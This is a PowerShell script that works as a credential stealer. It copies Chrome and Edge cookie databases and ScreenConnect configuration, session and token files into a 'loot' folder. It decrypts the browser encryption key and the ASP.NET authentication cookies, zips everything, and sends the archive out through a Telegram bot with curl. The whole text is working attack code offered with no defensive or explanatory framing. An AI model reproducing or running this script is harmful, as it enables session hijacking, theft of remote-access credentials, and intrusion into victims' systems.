$ErrorActionPreference = 'Continue'
$L = "$env:TEMP\wd\loot"
$tmpd = "$env:TEMP\wd"
if (Test-Path $L) { Remove-Item $L -Recurse -Force }
New-Item -ItemType Directory -Path $L -Force | Out-Null

try { Add-Type -AssemblyName System.Security } catch { Add-Content -Path (Join-Path $L 'err.txt') -Value ("system.security: " + $_.Exception.Message) }
try { Add-Type -Path (Join-Path $tmpd 'sqlite-net.dll') } catch { Add-Content -Path (Join-Path $L 'err.txt') -Value ("sqlite load: " + $_.Exception.Message) }

Add-Content -Path (Join-Path $L 'whoami.txt') -Value ((whoami) + ' @ ' + $env:COMPUTERNAME)

$profiles = @(
  @{ p = (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data\Default'); n = 'chrome' },
  @{ p = (Join-Path $env:LOCALAPPDATA 'Microsoft\Edge\User Data\Default'); n = 'edge' }
)
foreach ($pr in $profiles) {
  foreach ($c in @('Network\Cookies','Cookies')) {
    $src = Join-Path $pr.p $c
    if (Test-Path $src) {
      try { Copy-Item $src (Join-Path $L ("db_{0}_{1}" -f $pr.n, [IO.Path]::GetFileName($c))) -Force }
      catch { Add-Content -Path (Join-Path $L 'err.txt') -Value ("copy " + $src + ": " + $_.Exception.Message) }
    }
  }
}

Get-ChildItem -Path $env:ProgramData -Filter 'ScreenConnect*' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  Get-ChildItem $_.FullName -Recurse -File -Force -ErrorAction SilentlyContinue |
    Where-Object { $_.Name -match '\.(config|json|xml|txt|db|session)$' -or $_.Name -match 'ASPXAUTH|session|token|auth' } |
    Copy-Item -Destination $L -Force -ErrorAction SilentlyContinue
}

Get-ChildItem -Path $L -Filter 'db_*' -File | Where-Object { $_.Name -notmatch '\.(bak|plain)$' } | ForEach-Object {
  $db = $_
  $pdir = if ($db.Name -match 'chrome') { (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data\Default') } else { (Join-Path $env:LOCALAPPDATA 'Microsoft\Edge\User Data\Default') }
  $key = $null
  $ls = Join-Path $pdir 'Local State'
  if (Test-Path $ls) {
    try {
      $j = Get-Content $ls -Raw | ConvertFrom-Json
      if ($j.os_crypt.encrypted_key) {
        $blob = [Convert]::FromBase64String($j.os_crypt.encrypted_key)
        if ($blob.Length -gt 5) { $blob = $blob[5..($blob.Length-1)] }
        $key = [System.Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'CurrentUser')
      }
    } catch { Add-Content -Path (Join-Path $L 'err.txt') -Value ("key: " + $_.Exception.Message) }
  }
  try {
    $cn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$($db.FullName);Read Only=True")
    $cn.Open()
    $cmd = $cn.CreateCommand()
    $cmd.CommandText = "SELECT host_key,name,value,hex(encrypted_value) FROM cookies WHERE name LIKE '%ASPXAUTH%' OR name LIKE '%.AspNet%' OR host_key LIKE '%screenconnect%';"
    $rd = $cmd.ExecuteReader()
    while ($rd.Read()) {
      $h_ = [string]$rd.GetValue(0); $n_ = [string]$rd.GetValue(1); $v_ = [string]$rd.GetValue(2); $x_ = [string]$rd.GetValue(3)
      $plain = $v_
      if (-not $plain -and $x_) {
        $enc = [byte[]]::new($x_.Length / 2)
        for ($i = 0; $i -lt $enc.Length; $i++) { $enc[$i] = [Convert]::ToByte($x_.Substring($i*2, 2), 16) }
        $pre = [Text.Encoding]::ASCII.GetString($enc[0..2])
        if (($pre -eq 'v10' -or $pre -eq 'v20') -and $key) {
          $nonce = $enc[3..14]; $tag = $enc[($enc.Length-16)..($enc.Length-1)]; $ct = $enc[15..($enc.Length-17)]
          try { $a = [System.Security.Cryptography.AesGcm]::new($key); $pt = New-Object byte[] $ct.Length; $a.Decrypt($nonce, $ct, $tag, $pt); $plain = [Text.Encoding]::UTF8.GetString($pt); $a.Dispose() } catch { Add-Content -Path (Join-Path $L 'err.txt') -Value ("aesgcm: " + $_.Exception.Message) }
        } else {
          try { $pt = [System.Security.Cryptography.ProtectedData]::Unprotect($enc, $null, 'CurrentUser'); $plain = [Text.Encoding]::UTF8.GetString($pt) } catch { Add-Content -Path (Join-Path $L 'err.txt') -Value ("dpapi: " + $_.Exception.Message) }
        }
      }
      if ($plain) { Add-Content -Path (Join-Path $L 'aspxauth_plain.txt') -Value ("{0}`t{1}`t{2}" -f $h_, $n_, $plain) }
    }
    $rd.Close(); $cn.Close()
  } catch { Add-Content -Path (Join-Path $L 'err.txt') -Value ("sqlite: " + $_.Exception.Message) }
}

# --- staging-copy zip: copy each file to _stage with retries, then zip _stage ---
$stage = Join-Path $L '_stage'
if (Test-Path $stage) { Remove-Item $stage -Recurse -Force }
New-Item -ItemType Directory -Path $stage -Force | Out-Null

Get-ChildItem -Path $L -File | Where-Object { $_.Name -notin @('loot.zip') } | ForEach-Object {
  $src = $_.FullName
  $dst = Join-Path $stage $_.Name
  for ($try = 0; $try -lt 5; $try++) {
    try { [IO.File]::Copy($src, $dst, $true); break }
    catch { Start-Sleep -Milliseconds 500 }
  }
}

$zip = Join-Path $L 'loot.zip'
if (Test-Path $zip) { Remove-Item $zip -Force }
try {
  Compress-Archive -Path (Join-Path $stage '*') -DestinationPath $zip -Force
} catch {
  Add-Content -Path (Join-Path $L 'err.txt') -Value ("zip: " + $_.Exception.Message)
}

# --- send via curl ---
if (Test-Path $zip) {
  $r = & curl.exe -s -F ("chat_id=" + $env:CHAT) -F ("document=@" + $zip) ("https://api.telegram.org/bot" + $env:TOK + "/sendDocument")
  Add-Content -Path (Join-Path $L 'send_result.txt') -Value $r
}